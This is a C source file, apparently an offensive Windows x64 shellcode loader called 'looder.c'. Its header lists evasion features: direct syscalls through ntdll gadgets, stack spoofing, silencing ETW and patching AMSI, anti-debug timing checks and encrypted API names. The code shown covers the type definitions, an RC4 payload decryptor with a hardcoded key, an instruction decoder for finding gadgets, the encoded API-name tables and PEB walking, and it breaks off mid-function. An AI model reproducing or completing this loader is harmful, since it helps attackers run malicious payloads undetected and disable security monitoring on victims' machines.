/*
 * looder.c - a direct-syscall Windows x64 loader with the full evasion set.
 *
 * Target: Windows x64 (mingw-w64 / GCC).  No <windows.h>, no C runtime, no
 * imports at all.
 *
 *   x86_64-w64-mingw32-gcc -O2 -fno-builtin -fno-stack-protector \
 *       -DLOADER_NO_CRT -nostdlib -e mainCRTStartup -o looder.exe looder.c
 *
 * What this does that a plain direct-syscall loader does not:
 *
 *   1. The payload runs from an IMAGE backed page (.bss), never from a
 *      private allocation - there is no private executable memory for a
 *      kernel or hypervisor scanner to find.
 *   2. Every syscall goes through a `syscall; ret` gadget that already
 *      exists inside ntdll, so the loader never creates executable memory
 *      of its own either.
 *   3. The RSP spoof puts two ntdll addresses in front of the caller, and
 *      a fallback exists for machines with CET shadow stacks enabled.
 *   4. ETW is silenced before AMSI, and both before any other work, so the
 *      loader's own actions are not recorded.
 *   5. The AMSI/ETW patches are reverted as soon as the payload is done, so
 *      no standing evidence is left in memory.
 *   6. The thread's TEB is made to describe the fabricated stack, so a
 *      user mode stack walk sees a consistent picture.
 *   7. The fabricated stack is the size of the real one and carries a
 *      proper frame chain with shadow space.
 *   8. Every non-volatile register survives the payload, RBP points into
 *      the fabricated stack, and the volatile registers are cleared.
 *   9. The loader's own state (the real stack pointer, the ret gadget) is
 *      wiped from memory as soon as the payload returns.
 *  10. No API name exists in the binary in plaintext - they are decoded
 *      from an encoded table at the moment they are needed.
 *  11. The syscall stub does not use the canonical `mov eax, imm32` shape.
 *  12. The decoys carry structured, low entropy content and stay alive
 *      across the execution.
 *  13. A fast timing oracle: 100 ms instead of a second, plus a cycle to
 *      wall clock ratio check that catches single stepping.
 *  14. The loader verifies that its own image has not been tampered with.
 *
 * Modes:
 *   looder.exe                 run the payload in this process (default)
 *   looder.exe --detach        run it in a detached child instead
 *   looder.exe --no-patch      skip the AMSI/ETW patches
 *   looder.exe --quiet         minimal footprint: no anti-debug, no patches
 *   looder.exe --no-spoof      use the CET safe `call` entry
 *   looder.exe --payload       internal: the flag a detached child gets
 */

#include <stddef.h>

/* --- BEGIN PORTABLE CORE A --- */
/* ================================================================== */
/* 0. Types                                                            */
/* ================================================================== */

typedef unsigned char      u8;
typedef unsigned short     u16;
typedef unsigned int       u32;
typedef unsigned long long u64;
typedef int                 i32;
typedef long long           i64;
typedef void*               ptr;
typedef unsigned long long  usize;

typedef i32   NTSTATUS;
typedef u64   ULONG64;
typedef u32   ULONG;
typedef u32   DWORD;
typedef u32   SIZE_T;
typedef u16   WORD;
typedef int   BOOL;
typedef u64   UINT_PTR;

#define MY_TRUE  1
#define MY_FALSE 0
#define NT_SUCCESS(x) (((NTSTATUS)(x)) >= 0)

/* ================================================================== */
/* 1. Configuration                                                     */
/* ================================================================== */

#define DECOY_COUNT        6
#define FAKE_STACK_FALLBACK (512 * 1024)
#define FAKE_STACK_FRAMES  18
#define FRAME_STRIDE       0x60
#define KEY_LENGTH         16
#define MAIN_KEY {0xde,0xad,0xbe,0xef,0xca,0xfe,0xba,0xbe,0x13,0x37,0x42,0x42,0x99,0x88,0x77,0x66}

/* The payload is staged in an image backed page, so it needs no private
 * allocation of its own.  The size has to be a multiple of the page size:
 * the area is page aligned, so a page sized area makes the data that
 * follows it start on a fresh page - that way flipping the area to
 * executable cannot take any other variable with it. */
#define PAYLOAD_AREA_SIZE  0x2000

#if (PAYLOAD_AREA_SIZE & 0xFFF) != 0
#error "PAYLOAD_AREA_SIZE must be a multiple of the page size"
#endif


/* anti-debug sampling window */
#define TIMING_SLEEP_MS    100

/* the decrypted payload has to decode into at least this many
 * instructions, otherwise the key was wrong */
#define PAYLOAD_MIN_INSNS  8

#ifndef ENABLE_AMSI_PATCH
#define ENABLE_AMSI_PATCH  1
#endif
#ifndef ENABLE_ETW_PATCH
#define ENABLE_ETW_PATCH   1
#endif
#ifndef ALLOW_DECOYS
#define ALLOW_DECOYS       1
#endif

/* --- END PORTABLE CORE A --- */

/* ================================================================== */
/* 2. Structures                                                        */
/* ================================================================== */

typedef struct _MY_DOS_HEADER {
    u16 e_magic;
    u16 e_cblp, e_cp, e_crlc, e_cparhdr, e_minalloc, e_maxalloc;
    u16 e_ss, e_sp, e_csum, e_ip, e_cs, e_lfarlc, e_ovno;
    u16 e_res[4];
    u16 e_oemid, e_oeminfo;
    u16 e_res2[10];
    i32 e_lfanew;
} MY_DOS_HEADER;

#define MY_DOS_SIGNATURE 0x5A4D

typedef struct _MY_DATA_DIRECTORY { DWORD VirtualAddress, Size; } MY_DATA_DIRECTORY;

typedef struct _MY_FILE_HEADER {
    u16 Machine, NumberOfSections;
    DWORD TimeDateStamp, PointerToSymbolTable, NumberOfSymbols;
    u16 SizeOfOptionalHeader, Characteristics;
} MY_FILE_HEADER;

typedef struct _MY_OPTIONAL_HEADER {
    u16 Magic;
    u8  MajorLinkerVersion, MinorLinkerVersion;
    DWORD SizeOfCode, SizeOfInitializedData, SizeOfUninitializedData;
    DWORD AddressOfEntryPoint, BaseOfCode;
    u64 ImageBase;
    DWORD SectionAlignment, FileAlignment;
    u16 MajorOperatingSystemVersion, MinorOperatingSystemVersion;
    u16 MajorImageVersion, MinorImageVersion;
    u16 MajorSubsystemVersion, MinorSubsystemVersion;
    DWORD Win32VersionValue;
    DWORD SizeOfImage, SizeOfHeaders, CheckSum;
    u16 Subsystem, DllCharacteristics;
    u64 SizeOfStackReserve, SizeOfStackCommit, SizeOfHeapReserve, SizeOfHeapCommit;
    DWORD LoaderFlags, NumberOfRvaAndSizes;
    MY_DATA_DIRECTORY DataDirectory[16];
} MY_OPTIONAL_HEADER;

typedef struct _MY_NT_HEADERS {
    DWORD Signature;
    MY_FILE_HEADER FileHeader;
    MY_OPTIONAL_HEADER OptionalHeader;
} MY_NT_HEADERS;

#define MY_NT_SIGNATURE 0x00004550
#define MY_DIRECTORY_ENTRY_EXPORT 0

typedef struct _MY_SECTION_HEADER {
    u8  Name[8];
    DWORD VirtualSize, VirtualAddress, SizeOfRawData, PointerToRawData;
    DWORD PointerToRelocations, PointerToLinenumbers;
    WORD NumberOfRelocations, NumberOfLinenumbers;
    DWORD Characteristics;
} MY_SECTION_HEADER;

#define MY_SCN_MEM_EXECUTE 0x20000000

typedef struct _MY_EXPORT_DIRECTORY {
    DWORD Characteristics, TimeDateStamp;
    WORD MajorVersion, MinorVersion;
    DWORD Name, Base, NumberOfFunctions, NumberOfNames;
    DWORD AddressOfFunctions, AddressOfNames, AddressOfNameOrdinals;
} MY_EXPORT_DIRECTORY;

typedef struct _LIST_ENTRY { struct _LIST_ENTRY *Flink, *Blink; } LIST_ENTRY, *PLIST_ENTRY;
typedef struct _MY_UNICODE_STRING { u16 Length, MaximumLength; u16* Buffer; } MY_UNICODE_STRING;

typedef struct _MY_LDR_ENTRY {
    LIST_ENTRY InLoadOrder, InMemoryOrder, InInitOrder;
    ptr DllBase, EntryPoint;
    u32 Padding;
    MY_UNICODE_STRING FullDllName, BaseDllName;
} MY_LDR_ENTRY;

typedef struct _MY_PEB_LDR_DATA {
    ULONG Length; u8 Initialized, Padding[3]; ptr SsHandle;
    LIST_ENTRY InLoadOrder, InMemoryOrder, InInitOrder;
} MY_PEB_LDR_DATA;

typedef struct _MY_PEB {
    u8  InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, BitField;
    ptr Mutant, ImageBaseAddress, Ldr, ProcessParameters, SubSystemData, ProcessHeap;
} MY_PEB;

/* x64 TEB: the NT_TIB is the first 0x38 bytes */
#define TEB_STACK_BASE   0x08
#define TEB_STACK_LIMIT  0x10

#define KUSD_BASE            0x7FFE0000
#define KUSD_TICK_MULTIPLIER (KUSD_BASE + 0x004)
#define KUSD_TICK_COUNT_QUAD (KUSD_BASE + 0x320)

typedef struct _KSYSTEM_TIME {
    volatile ULONG LowPart;
    volatile i32 High1Time, High2Time;
} KSYSTEM_TIME;

typedef struct _MY_CONTEXT {
    u64 P1Home, P2Home, P3Home, P4Home, P5Home, P6Home;
    u32 ContextFlags, MxCsr;
    u16 SegCs, SegDs, SegEs, SegFs, SegGs, SegSs;
    u32 EFlags;
    u64 Dr0, Dr1, Dr2, Dr3, Dr6, Dr7;
    u8  Reserved[0x4D0 - 0x78];
} MY_CONTEXT;

#define CONTEXT_DEBUG_REGISTERS 0x00110010u

#define PROCESS_DEBUG_PORT          0x07
#define PROCESS_DEBUG_OBJECT_HANDLE 0x1E
#define PROCESS_DEBUG_FLAGS         0x1F
#define THREAD_HIDE_FROM_DEBUGGER   0x11

#define PAGE_READWRITE    0x04
#define PAGE_EXECUTE_READ 0x20
#define PAGE_EXECUTE_RW   0x40
#define MEM_COMMIT        0x1000
#define MEM_RESERVE       0x2000
#define MEM_PRIVATE       0x20000
#define MEM_RELEASE       0x8000

/* ================================================================== */
/* 3. Globals                                                          */
/* ================================================================== */

ptr g_RealRsp = 0;        /* the live stack pointer, wiped after the run */
ptr g_RetGadget = 0;      /* the ntdll ret used for the RSP spoof      */
u64 g_ScReturn = 0;       /* the payload's return value                 */

static ptr g_hNtdll = 0, g_hKernel32 = 0;

static DWORD g_SsnAllocate = 0, g_SsnProtect = 0, g_SsnFree = 0, g_SsnDelay = 0;
static DWORD g_SsnQueryProcess = 0, g_SsnSetThreadInfo = 0, g_SsnGetContext = 0;
static DWORD g_SsnWriteVm = 0;

static ptr g_GadgetAllocate = 0, g_GadgetProtect = 0, g_GadgetFree = 0;
static ptr g_GadgetDelay = 0, g_GadgetQueryProcess = 0, g_GadgetSetThreadInfo = 0;
static ptr g_GadgetGetContext = 0, g_GadgetWriteVm = 0;

/* the pool of real ntdll `syscall; ret` gadgets */
#define GADGET_POOL 64
static ptr  g_Pool[GADGET_POOL];
static DWORD g_PoolCount = 0, g_PoolSeq = 0;

/* the ret gadgets used to fill the spoofed stack slot */
#define RET_GADGETS 8
static ptr   g_RetPool[RET_GADGETS];
static DWORD g_RetPoolCount = 0, g_RetSeq = 0;

/* CET shadow stacks make the extra `ret` illegal.  This one is global
 * because the assembly stub reads it by name. */
u64 g_NoSpoof = 0;

/* skip the amsi/etw patches entirely */
static int g_NoPatch = 0;

/* the minimal footprint: no anti-debug syscalls, no patches.  A normal
 * program never calls NtQueryInformationProcess(ProcessDebugPort) or
 * NtGetContextThread, so those calls are themselves a signature. */
static int g_Quiet = 0;

static u64 g_RngState[4] = {0, 0, 0, 0};

/* the payload blob lives at the bottom of the file */
extern unsigned char encrypted_shellcode[];
extern unsigned long encrypted_shellcode_len;

#ifdef LOADER_TRACE
#include <stdio.h>
#define TRACE(...) do { fprintf(stderr, "[trace] "); fprintf(stderr, __VA_ARGS__); fprintf(stderr, "\n"); fflush(stderr); } while (0)
#else
#define TRACE(...) do { } while (0)
#endif

/* --- BEGIN PORTABLE CORE B --- */
/* ================================================================== */
/* 4. Small helpers                                                    */
/* ================================================================== */

static void ZeroBuf(volatile u8* p, usize n) { while (n--) *p++ = 0; }
static void CopyBuf(u8* d, const u8* s, usize n) { while (n--) *d++ = *s++; }

static usize LocalLen(const char* s) {
    const volatile char* p = (const volatile char*)s;
    usize n = 0;
    while (p[n]) n++;
    return n;
}

static u64 Rotl64(u64 x, int k) { return (x << k) | (x >> (64 - k)); }

static u64 RngNext(void) {
    u64* s = g_RngState;
    u64 result = Rotl64(s[1] * 5, 7) * 9;
    u64 t = s[1] << 17;
    s[2] ^= s[0]; s[3] ^= s[1]; s[1] ^= s[2]; s[0] ^= s[3];
    s[2] ^= t; s[3] = Rotl64(s[3], 45);
    return result;
}

static void RngSeed(u64 seed) {
    u64 z = seed;
    int i;
    for (i = 0; i < 4; i++) {
        z += 0x9E3779B97F4A7C15ull;
        u64 x = z;
        x = (x ^ (x >> 30)) * 0xBF58476D1CE4E5B9ull;
        x = (x ^ (x >> 27)) * 0x94D049BB133111EBull;
        g_RngState[i] = x ^ (x >> 31);
    }
    for (i = 0; i < 16; i++) (void)RngNext();
}

static u32 RngRange(u32 n) { return n ? (u32)(RngNext() % n) : 0; }

static void RngFill(u8* buf, usize n) {
    usize i = 0;
    while (i + 8 <= n) { u64 v = RngNext(); CopyBuf(buf + i, (const u8*)&v, 8); i += 8; }
    if (i < n) { u64 v = RngNext(); CopyBuf(buf + i, (const u8*)&v, n - i); }
}

/* ================================================================== */
/* 5. RC4 - static MAIN_KEY, no runtime key derivation                  */
/* ================================================================== */

typedef struct { u8 S[256]; int i, j; } RC4_CTX;

static void RC4_Init(RC4_CTX* ctx, const u8* key, DWORD keyLen) {
    int i, j = 0;
    for (i = 0; i < 256; i++) ctx->S[i] = (u8)i;
    ctx->i = ctx->j = 0;
    if (!keyLen) return;
    for (i = 0; i < 256; i++) {
        u8 t;
        j = (j + ctx->S[i] + key[i % keyLen]) & 0xFF;
        t = ctx->S[i]; ctx->S[i] = ctx->S[j]; ctx->S[j] = t;
    }
}

static void RC4_Crypt(RC4_CTX* ctx, u8* data, DWORD dataLen) {
    DWORD n;
    for (n = 0; n < dataLen; n++) {
        u8 t;
        ctx->i = (ctx->i + 1) & 0xFF;
        ctx->j = (ctx->j + ctx->S[ctx->i]) & 0xFF;
        t = ctx->S[ctx->i]; ctx->S[ctx->i] = ctx->S[ctx->j]; ctx->S[ctx->j] = t;
        data[n] ^= ctx->S[(ctx->S[ctx->i] + ctx->S[ctx->j]) & 0xFF];
    }
}

/* ================================================================== */
/* 6. x86-64 instruction length decoder                                 */
/*    used to prove that a candidate 0xC3 really is a `ret`            */
/* ================================================================== */

static int DecodeInsnLen(const u8* p, usize avail) {
    usize i = 0;
    u8 op;
    int has_modrm = 0, imm = 0, cond_imm = 0, opsize16 = 0, rexW = 0;
    u8 modrm = 0;

    if (avail < 1) return 0;
    for (;;) {
        u8 b;
        if (i >= avail) return 0;
        b = p[i];
        if (b == 0xF0 || b == 0xF2 || b == 0xF3 || b == 0x2E || b == 0x36 ||
            b == 0x3E || b == 0x26 || b == 0x64 || b == 0x65) { i++; continue; }
        if (b == 0x66) { opsize16 = 1; i++; continue; }
        if (b == 0x67) { i++; continue; }
        break;
    }
    if (i >= avail) return 0;
    if (p[i] >= 0x40 && p[i] <= 0x4F) { rexW = (p[i] & 0x08) ? 1 : 0; i++; }
    if (i >= avail) return 0;
    op = p[i++];

    /* VEX2 (C5 vex op), VEX3 (C4 vex1 vex2 op), EVEX (62 P0 P1 P2 op).
     * In 64-bit mode these are never BOUND/other legacy encodings.
     * Skip the prefix bytes, then decode modrm/sib/disp as usual.
     * We do not decode the per-opcode immediate here; for the gadget
     * scanner a 1-byte de-sync on a VEX insn with imm8 is harmless. */
    if (op == 0xC5 || op == 0xC4 || op == 0x62) {
        usize skip = (op == 0xC5) ? 1u : (op == 0xC4) ? 2u : 3u;
        usize pos  = i + skip;  /* points at actual opcode */
        u8 mr; int mod, rm;
        if (pos + 1 > avail) return 0;
        pos++;                  /* consume actual opcode  */
        if (pos >= avail) return 0;
        mr  = p[pos++];
        mod = (mr >> 6) & 3;
        rm  = mr & 7;
        if (mod != 3) {
            if (rm == 4) {
                u8 sib;
                if (pos >= avail) return 0;
                sib = p[pos++];
                if (mod == 0 && (sib & 7) == 5) pos += 4;
            } else if (mod == 0 && rm == 5) {
                pos += 4;
            }
            if      (mod == 1) pos += 1;
            else if (mod == 2) pos += 4;
        }
        return (pos > avail) ? 0 : (int)pos;
    }

    if (op == 0x0F) {
        u8 op2;
        if (i >= avail) return 0;
        op2 = p[i++];
        switch (op2) {
        case 0x05: case 0x06: case 0x07: case 0x08: case 0x09: case 0x0A:
        case 0x0B: case 0x0E: case 0x30: case 0x31: case 0x32: case 0x33:
        case 0x34: case 0x35: case 0x37: case 0x77: case 0xA0: case 0xA1:
        case 0xA2: case 0xA8: case 0xA9: case 0xAA: case 0xB9:
        case 0xC8: case 0xC9: case 0xCA: case 0xCB: case 0xCC: case 0xCD:
        case 0xCE: case 0xCF:
            has_modrm = 0; break;
        case 0x80: case 0x81: case 0x82: case 0x83: case 0x84: case 0x85:
        case 0x86: case 0x87: case 0x88: case 0x89: case 0x8A: case 0x8B:
        case 0x8C: case 0x8D: case 0x8E: case 0x8F:
            has_modrm = 0; imm = 4; break;
        case 0x70: case 0x71: case 0x72: case 0x73: case 0xA4: case 0xAC:
        case 0xC4: case 0xC5: case 0xB8: case 0xBA:
            has_modrm = 1; imm = 1; break;
        case 0x38: case 0x3A:
            has_modrm = 1;
            if (op2 == 0x3A) imm = 1;
            break;
        default: has_modrm = 1; break;
        }
    } else {
        switch (op) {
        case 0x00: case 0x01: case 0x02: case 0x03:
        case 0x08: case 0x09: case 0x0A: case 0x0B:
        case 0x10: case 0x11: case 0x12: case 0x13:
        case 0x18: case 0x19: case 0x1A: case 0x1B:
        case 0x20: case 0x21: case 0x22: case 0x23:
        case 0x28: case 0x29: case 0x2A: case 0x2B:
        case 0x30: case 0x31: case 0x32: case 0x33:
        case 0x38: case 0x39: case 0x3A: case 0x3B:
        case 0x63: has_modrm = 1; break;  /* MOVSXD; 0x62 is EVEX, handled above */
        case 0x69: has_modrm = 1; imm = opsize16 ? 2 : 4; break;
        case 0x6B: has_modrm = 1; imm = 1; break;
        case 0x68: imm = opsize16 ? 2 : 4; break;
        case 0x6A: imm = 1; break;
        case 0x70: case 0x71: case 0x72: case 0x73: case 0x74: case 0x75:
        case 0x76: case 0x77: case 0x78: case 0x79: case 0x7A: case 0x7B:
        case 0x7C: case 0x7D: case 0x7E: case 0x7F: imm = 1; break;
        case 0x80: has_modrm = 1; imm = 1; break;
        case 0x81: has_modrm = 1; imm = opsize16 ? 2 : 4; break;
        case 0x82: has_modrm = 1; imm = 1; break;
        case 0x83: has_modrm = 1; imm = 1; break;
        case 0x84: case 0x85: case 0x86: case 0x87:
        case 0x88: case 0x89: case 0x8A: case 0x8B:
        case 0x8C: case 0x8D: case 0x8E: case 0x8F: has_modrm = 1; break;
        case 0xC0: case 0xC1: has_modrm = 1; imm = 1; break;
        case 0xC6: has_modrm = 1; imm = 1; break;
        case 0xC7: has_modrm = 1; imm = opsize16 ? 2 : 4; break;
        case 0xD0: case 0xD1: case 0xD2: case 0xD3: has_modrm = 1; break;
        case 0xD8: case 0xD9: case 0xDA: case 0xDB:
        case 0xDC: case 0xDD: case 0xDE: case 0xDF: has_modrm = 1; break;
        case 0xE0: case 0xE1: case 0xE2: case 0xE3: imm = 1; break;
        case 0xE4: case 0xE5: case 0xE6: case 0xE7: imm = 1; break;
        case 0xE8: case 0xE9: imm = 4; break;
        case 0xEA: imm = opsize16 ? 2 : 4; break;
        case 0xEB: imm = 1; break;
        case 0xF6: has_modrm = 1; cond_imm = 1; break;
        case 0xF7: has_modrm = 1; cond_imm = 2; break;
        case 0xFE: case 0xFF: has_modrm = 1; break;
        case 0xB0: case 0xB1: case 0xB2: case 0xB3:
        case 0xB4: case 0xB5: case 0xB6: case 0xB7: imm = 1; break;
        case 0xB8: case 0xB9: case 0xBA: case 0xBB:
        case 0xBC: case 0xBD: case 0xBE: case 0xBF:
            imm = rexW ? 8 : (opsize16 ? 2 : 4); break;
        case 0xC2: imm = 2; break;
        case 0xC3: break;
        /* 0xC4/0xC5 are VEX prefixes in 64-bit mode, handled before the switch */
        case 0xC8: imm = 3; break;
        case 0xCA: imm = 2; break;
        case 0xCD: imm = 1; break;
        case 0xA8: imm = 1; break;
        case 0xA9: imm = opsize16 ? 2 : 4; break;
        default: break;
        }
    }

    if (has_modrm) {
        int mod, rm;
        usize disp = 0;
        if (i >= avail) return 0;
        modrm = p[i++];
        mod = (modrm >> 6) & 3;
        rm  = modrm & 7;
        if (mod == 3) {
            /* register direct */
        } else {
            if (rm == 4) {
                u8 sib;
                if (i >= avail) return 0;
                sib = p[i++];
                if (mod == 0 && (sib & 7) == 5) disp = 4;
            } else if (mod == 0 && rm == 5) {
                disp = 4;
            }
            if (mod == 1) disp = 1;
            else if (mod == 2) disp = 4;
        }
        i += disp;
    }
    if (cond_imm) {
        int reg = (modrm >> 3) & 7;
        if (reg <= 1) {
            if (cond_imm == 1) imm = 1;
            else imm = opsize16 ? 2 : 4;
        }
    }
    i += (usize)imm;
    if (i > avail) return 0;
    return (int)i;
}

static int IsEpilogueByte(const u8* prev, int prevLen) {
    if (!prev || prevLen <= 0) return 0;
    if (prevLen == 1) {
        u8 b = prev[0];
        if (b == 0x5D || b == 0x5B || b == 0x5E || b == 0x5F || b == 0x5C) return 1;
        if (b == 0xC9) return 1;
        if (b == 0x90 || b == 0xCC) return 1;
        return 0;
    }
    if (prevLen >= 4 && prev[0] == 0x48 && prev[1] == 0x83 && prev[2] == 0xC4) return 1;
    return 0;
}

/* --- END PORTABLE CORE B --- */

/* ================================================================== */
/* 7. Obfuscated API names                                              */
/*    No API name exists in the binary in plaintext.                   */
/* ================================================================== */

enum {
    NAME_NTDLL, NAME_KERNEL32, NAME_AMSI,
    NAME_NT_ALLOC, NAME_NT_PROTECT, NAME_NT_FREE, NAME_NT_DELAY,
    NAME_NT_QPROC, NAME_NT_SETTHR, NAME_NT_GETCTX, NAME_NT_WRITEVM, NAME_NT_TERM,
    NAME_SETCC, NAME_GETCMDLINE, NAME_GETMODPATH, NAME_CREATEPROC,
    NAME_CLOSEHANDLE, NAME_WAITSINGLE,
    NAME_AMSISCAN, NAME_ETWWRITE, NAME_ETWFULL, NAME_ETWXFER,
    NAME_LOADLIB, NAME_MITPOLICY, NAME_RTLUSTART, NAME_BASETHREAD, NAME_COUNT
};

static const u8 kEnc_NTDLL[]      = { 0x09,0x34,0x34,0x4e,0x60,0x86,0xee,0x2e,0x18,0xe6 };
static const u8 kEnc_KERNEL32[]   = { 0x0c,0x31,0x27,0x5c,0x7e,0x9f,0xac,0xfd,0xd2,0xa4,0xd4,0x96,0xb0 };
static const u8 kEnc_AMSI[]       = { 0x08,0x3b,0x2f,0x5d,0x63,0xc4,0xb4,0x36,0x18 };
static const u8 kEnc_NT_ALLOC[]   = { 0x17,0x14,0x34,0x6b,0x60,0x86,0xa9,0x2d,0x03,0xee,0xd7,0x80,0xb3,0x50,0x54,0x7f,0x53,0xb6,0xef,0xef,0xff,0xe5,0x0a,0x3b };
static const u8 kEnc_NT_PROTECT[] = { 0x16,0x14,0x34,0x7a,0x7a,0x85,0xa4,0x2f,0x01,0xee,0xa6,0x93,0xba,0xae,0x57,0x13,0x58,0x97,0x87,0xe7,0xfd,0xe0,0x03 };
static const u8 kEnc_NT_FREE[]    = { 0x13,0x14,0x34,0x60,0x7a,0x9f,0xb7,0x18,0x1b,0xe8,0xc4,0x9f,0xab,0x56,0x0f,0x0f,0x5f,0xb5,0xb2,0x93 };
static const u8 kEnc_NT_DELAY[]   = { 0x10,0x14,0x34,0x6e,0x67,0x86,0xbb,0x3b,0xe7,0x12,0xd7,0x8d,0x87,0xae,0x63,0x01,0x5e };
static const u8 kEnc_NT_QPROC[]   = { 0x19,0x14,0x34,0x7b,0x77,0x9f,0xaa,0x3b,0xfb,0xe4,0xd6,0x99,0xba,0x57,0x7b,0x7e,0x5b,0xb5,0x8e,0xfa,0xfa,0xe5,0x35,0x4f,0x51,0x89 };
static const u8 kEnc_NT_SETTHR[]  = { 0x16,0x14,0x34,0x7d,0x67,0x8e,0xd3,0x30,0x06,0xe5,0xc2,0x97,0xab,0xae,0x63,0x01,0x5e,0xae,0x88,0x9c,0xc7,0x13,0x34 };
static const u8 kEnc_NT_GETCTX[]  = { 0x12,0x14,0x34,0x61,0x67,0x8e,0xd5,0x31,0x1e,0xee,0xd7,0xe2,0xb8,0x4e,0x60,0x7c,0x57,0xbb,0x84 };
static const u8 kEnc_NT_WRITEVM[] = { 0x14,0x14,0x34,0x71,0x7a,0x9b,0xa4,0x2f,0xf6,0xe3,0xc2,0x9e,0x87,0x43,0x6c,0x27,0x57,0xb7,0xb1,0x9c,0xf3 };
static const u8 kEnc_NT_TERM[]    = { 0x12,0x14,0x34,0x7e,0x67,0x80,0xaf,0x2b,0x1e,0xfb,0xc4,0x8f,0x5c,0x50,0x69,0x0d,0x57,0x49,0xb5 };
static const u8 kEnc_SETCC[]      = { 0x15,0x09,0x27,0x5e,0x89,0x85,0xae,0x3d,0x1d,0xe6,0xd7,0xad,0xb8,0x50,0x6c,0x2a,0x53,0xb4,0x84,0xe6,0xc7,0xe0 };
static const u8 kEnc_GETCMDLINE[] = { 0x0f,0x1d,0x27,0x5e,0x89,0x85,0xaf,0x37,0x03,0xe4,0xd4,0xb6,0xb3,0x54,0x67,0x19 };
static const u8 kEnc_GETMODPATH[] = { 0x12,0x1d,0x27,0x5e,0x9f,0x85,0xb4,0x3f,0x18,0xff,0xb6,0x93,0xb0,0x5f,0x0e,0x13,0x5f,0xbf,0x99 };
static const u8 kEnc_CREATEPROC[] = { 0x0e,0x19,0x32,0x4f,0x6b,0x8e,0xb7,0x12,0x12,0xe5,0xd5,0x8f,0xb9,0x51,0x71 };
static const u8 kEnc_CLOSEHANDLE[]= { 0x0b,0x19,0x2c,0x59,0x79,0x9f,0xd0,0x23,0x1e,0xfe,0xcc,0x8f };
static const u8 kEnc_WAITSINGLE[]= { 0x13,0x0d,0x23,0x43,0x78,0xbc,0xa9,0x3c,0xf1,0xe3,0xce,0x91,0xb0,0x5f,0x09,0x0c,0x5a,0xbf,0x85,0x9e };
static const u8 kEnc_AMSISCAN[]   = { 0x0e,0x1b,0x2f,0x5d,0x63,0xa1,0xb5,0x23,0x1e,0xd8,0xc7,0x90,0xb6,0x5f,0x6a };
static const u8 kEnc_ETWWRITE[]   = { 0x0d,0x1f,0x34,0x51,0x87,0x8c,0xb7,0x30,0x10,0xcd,0xc2,0x93,0xb8,0x5f };
static const u8 kEnc_ETWFULL[]    = { 0x11,0x1f,0x34,0x51,0x87,0x8c,0xb7,0x30,0x10,0xcd,0xc2,0x93,0xb8,0x5f,0x06,0x7f,0x58,0xb6 };
static const u8 kEnc_ETWXFER[]    = { 0x15,0x1f,0x34,0x51,0x87,0x8c,0xb7,0x30,0x10,0xcd,0xc2,0x93,0xb8,0x5f,0x74,0x7c,0x53,0xb4,0xb5,0xe0,0xc7,0xe0 };
static const u8 kEnc_LOADLIB[]    = { 0x0e,0x16,0x31,0x4b,0x68,0xa6,0xb3,0x2c,0x12,0xfb,0xc2,0xe3,0x57,0xaa,0x71 };
static const u8 kEnc_MITPOLICY[]  = { 0x1a,0x1d,0x27,0x5e,0x9c,0x80,0xa9,0x2d,0x07,0xe9,0xc5,0xb7,0xb3,0xae,0x63,0x09,0x53,0x4e,0x8b,0x99,0xfe,0x02,0x09,0x36,0x5b,0x79,0x7b };
static const u8 kEnc_RTLUSTART[]  = { 0x12,0x08,0x34,0x46,0x97,0x81,0xb7,0x3c,0xf0,0xe2,0xc2,0x8f,0xab,0x5e,0x75,0x7e,0x53,0x48,0xb4 };
static const u8 kEnc_BASETHREAD[] = { 0x13,0x18,0x23,0x5d,0x67,0xae,0xb0,0x3c,0x07,0xfb,0xd4,0xb3,0xbe,0x5b,0x54,0x1e,0x54,0x4f,0x8e,0xe5 };

static const u8* const kEncTable[NAME_COUNT] = {
    kEnc_NTDLL, kEnc_KERNEL32, kEnc_AMSI,
    kEnc_NT_ALLOC, kEnc_NT_PROTECT, kEnc_NT_FREE, kEnc_NT_DELAY,
    kEnc_NT_QPROC, kEnc_NT_SETTHR, kEnc_NT_GETCTX, kEnc_NT_WRITEVM, kEnc_NT_TERM,
    kEnc_SETCC, kEnc_GETCMDLINE, kEnc_GETMODPATH, kEnc_CREATEPROC,
    kEnc_CLOSEHANDLE, kEnc_WAITSINGLE,
    kEnc_AMSISCAN, kEnc_ETWWRITE, kEnc_ETWFULL, kEnc_ETWXFER,
    kEnc_LOADLIB, kEnc_MITPOLICY, kEnc_RTLUSTART, kEnc_BASETHREAD
};

static DWORD HashApi(const char* str) {
    DWORD hash = 5381;
    while (*str) hash = ((hash << 5) + hash) + ((u8)*str++ | 0x20);
    return hash;
}

/*
 * Decode an encoded name.
 *
 * The source byte is read through a volatile pointer and the function is
 * kept out of line on purpose: otherwise the optimizer folds the whole
 * decode into a constant and materialises the plaintext name as an
 * immediate in .text.
 */
__attribute__((noinline))
static int DecodeName(int id, char* buf) {
    const volatile u8* e = (const volatile u8*)kEncTable[id];
    int n = e[0], i;
    for (i = 0; i < n; i++) {
        u8 c = e[i + 1];
        c = (u8)((c ^ (u8)(0x5A + i * 7)) + (u8)(i * 31));
        buf[i] = (char)c;
    }
    buf[n] = 0;
    return n;
}

__attribute__((noinline))
static DWORD HashName(int id) {
    char buf[64];
    DecodeName(id, buf);
    return HashApi(buf);
}

/* the decoded name is needed as text in a couple of places */
__attribute__((noinline))
static const char* NameText(int id) {
    static char buf[64];
    DecodeName(id, buf);
    return buf;
}

/* ================================================================== */
/* 8. PEB walking and export resolution                                */
/* ================================================================== */

static ptr GetPEB(void) {
    ptr p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
}

static ptr GetTEB(void) {
    ptr p;
    __asm__ __volatile__("movq %%gs:0x30, %0" : "=r"(p));
    return p;
}

static ptr GetModuleByHash(DWORD mh) {
    MY_PEB* peb = (MY_PEB*)GetPEB();
    MY_PEB_LDR_DATA* ldr;
    PLIST_ENTRY head, cur;
    int guard = 0;
    if (!peb || !peb->Ldr) return 0;
    ldr = (MY_PEB_LDR_DATA*)peb->Ldr;
    head = &ldr->InMemoryOrder;
    cur = head->Flink;
    while (cur && cur != head && guard++ < 1024) {
        MY_LDR_ENTRY* e = (MY_LDR_ENTRY*)((u8*)cur - offsetof(MY_LDR_ENTRY, InMemoryOrder));
        if (e->BaseDllName.Buffer) {
            const u16* w = e->BaseDllName.Buffer;
            char n[64];
            int i = 0;
            while (i < 63 && w[i] && (i * 2) < (int)e->BaseDllName.Length) { n[i] = (char)w[i]; i++; }
            n[i] = 0;
            if (HashApi(n) == mh) return e->DllBase;
        }
